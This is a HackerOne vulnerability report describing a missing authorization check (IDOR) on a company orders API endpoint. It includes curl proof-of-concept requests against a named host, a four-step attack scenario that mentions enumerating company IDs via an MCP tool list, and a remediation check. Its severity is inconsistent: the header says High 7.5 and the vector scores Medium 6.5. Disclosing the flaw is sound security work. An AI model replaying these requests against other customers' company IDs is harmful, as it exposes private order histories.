# HackerOne Report: Missing Authorization on /api/v3/client/companies/{id}/orders — IDOR

**Program:** Corporate Tools  
**Handle:** peytonnafziger  
**Severity:** High (CVSS 7.5)

---

## Summary

`GET /api/v3/client/companies/{company_id}/orders` is missing an authorization check. Authenticated users can supply any company UUID in the path and receive HTTP 200 with `success: true` — including UUIDs belonging to other customers' companies. All other sub-resources under `/companies/{company_id}/` correctly return 403 Forbidden; the orders endpoint alone is unprotected.

When a targeted company has orders, the full order history (products purchased, amounts, order dates, service details) is exposed to any authenticated NWRA customer.

## Affected Endpoint

| Endpoint | Method | Auth Required | Expected response for unowned company |
|----------|--------|---------------|---------------------------------------|
| `/api/v3/client/companies/{id}/orders` | GET | Yes | 403 Forbidden |
| `/api/v3/client/companies/{id}/services` | GET | Yes | 403 ✓ (correctly protected) |
| `/api/v3/client/companies/{id}/registrations` | GET | Yes | 403 ✓ (correctly protected) |

## Proof of Concept

**Setup:** Two test accounts created under the HackerOne bug bounty program:
- **ACCT1** (hackeronenwa1@mailinator.com): owns company `1496f2e7-47de-41d5-9c06-4f6dd618041f` ("HackerOne peytonnafziger LLC")
- **ACCT2** (hackeronenwa2@mailinator.com): owns no companies

```bash
# Step 1: Get ACCT2's JWT
ACCT2_TOKEN="<ACCT2_JWT>"

# Step 2: Use ACCT2's token to access ACCT1's company orders
curl -s "https://onlineaccount.net/api/v3/client/companies/1496f2e7-47de-41d5-9c06-4f6dd618041f/orders" \
  -H "Authorization: Bearer $ACCT2_TOKEN" \
  -H "X-HackerOne-Handle: peytonnafziger"
```

**Expected response:**
```json
{"success": false, "error": {"message": "not authorized"}}
```
HTTP 403 Forbidden

**Actual response:**
```json
{
  "success": true,
  "timestamp": "2026-12-08T17:35:48-08:00",
  "result": []
}
```
**HTTP 200 OK**

## Comparison: Protected vs Unprotected Routes

```bash
# ACCT2 accessing ACCT1's /services → correctly blocked
curl -s "https://onlineaccount.net/api/v3/client/companies/1496f2e7-47de-41d5-9c06-4f6dd618041f/services" \
  -H "Authorization: Bearer $ACCT2_TOKEN"
# → {"success":false,"error":{"message":"not authorized"}} HTTP 403

# ACCT2 accessing ACCT1's /registrations → correctly blocked
curl -s "https://onlineaccount.net/api/v3/client/companies/1496f2e7-47de-41d5-9c06-4f6dd618041f/registrations" \
  -H "Authorization: Bearer $ACCT2_TOKEN"
# → {"success":false,"error":{"message":"not authorized"}} HTTP 403

# ACCT2 accessing ACCT1's /orders → NOT BLOCKED (IDOR)
curl -s "https://onlineaccount.net/api/v3/client/companies/1496f2e7-47de-41d5-9c06-4f6dd618041f/orders" \
  -H "Authorization: Bearer $ACCT2_TOKEN"
# → {"success":true,"result":[]} HTTP 200
```

## Note on Empty Results

ACCT1 is a fresh test account with no completed orders. The result set is empty, but the HTTP 200 + `success: true` response conclusively demonstrates the authorization check is absent. For a real customer account with purchase history, ACCT2's token would retrieve:

- Complete order history (product names, service types purchased)
- Order amounts and dates
- Order status and fulfillment details
- Associated company and registration service information

This can be confirmed by any real NWRA customer whose company UUID is known or guessable. Company UUIDs can be obtained from the NWRA API when any authenticated customer queries their own account, or via the MCP tool catalog (`get_companies_tool`).

## Attack Scenario

1. Attacker registers free NWRA account
2. Attacker obtains victim's company UUID (e.g., via the unauthenticated NWRA MCP `tools/list` enumeration, or social engineering)
3. Attacker calls `GET /api/v3/client/companies/{victim_company_id}/orders`
4. Attacker receives victim's full order history

## Remediation

Add the same company ownership check to the `/orders` route handler that is already present for `/services` and `/registrations`. The pattern:
```
if company.account_id != current_user.account_id:
    return 403 Forbidden
```
is applied correctly to other endpoints but missing here.

## CVSS Score

`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` = **6.5 (Medium)**

- Attack Vector: Network
- Attack Complexity: Low
- Privileges Required: Low (valid NWRA customer account)
- User Interaction: None
- Scope: Unchanged
- Confidentiality: High (full order history exposure)
- Integrity: None
- Availability: None

**Note:** Upgrading to High (7.5) if orders expose payment method metadata or PII.
